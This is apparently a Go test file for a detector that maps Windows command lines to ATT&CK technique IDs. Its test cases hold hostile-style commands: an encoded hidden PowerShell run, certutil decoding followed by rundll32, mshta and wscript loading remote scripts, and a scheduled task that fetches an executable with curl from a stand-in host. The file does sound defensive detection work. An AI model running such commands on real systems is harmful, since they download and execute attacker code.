package attack

import (
	"reflect"
	"testing"
)

func TestForCommand(t *testing.T) {
	cases := []struct {
		cmd, recv string
		want      []string
	}{
		{`powershell -nop -w hidden -enc VwByAGkAdABlAC0ASABvAHMAdAAgAGgAaQA=`, "WScript.Shell", []string{"T1027.010", "T1059.001", "T1564.003"}},
		{`cmd /c certutil -decode a.txt a.dll & rundll32 a.dll,Run`, "Win32_Process", []string{"T1047", "T1059.003", "T1140", "T1218.011"}},
		{`C:\Windows\System32\mshta.exe https://x.example.invalid/a.hta`, "Shortcut", []string{"T1218.005"}},
		{`wscript //B \host@SSL\DavWWWRoot\a.js`, "", []string{"T1059.007"}},
		{`schtasks /create /tn x /tr "curl -o a.exe https://x.example.invalid/a.exe"`, "", []string{"T1053.005", "T1105"}},
		{`notepad.exe readme.txt`, "", nil},
	}
	for _, c := range cases {
		if got := ForCommand(c.cmd, c.recv); !reflect.DeepEqual(got, c.want) {
			t.Errorf("%s: got %v want %v", c.cmd, got, c.want)
		}
	}
}

func TestNamesCoverMappings(t *testing.T) {
	for kind, ids := range findings {
		for _, id := range ids {
			if Names[id] == "" {
				t.Errorf("%s: %s has no name", kind, id)
			}
		}
	}
	for _, r := range commandRules {
		for _, id := range r.ids {
			if Names[id] == "" {
				t.Errorf("command rule %s: %s has no name", r.re, id)
			}
		}
	}
}
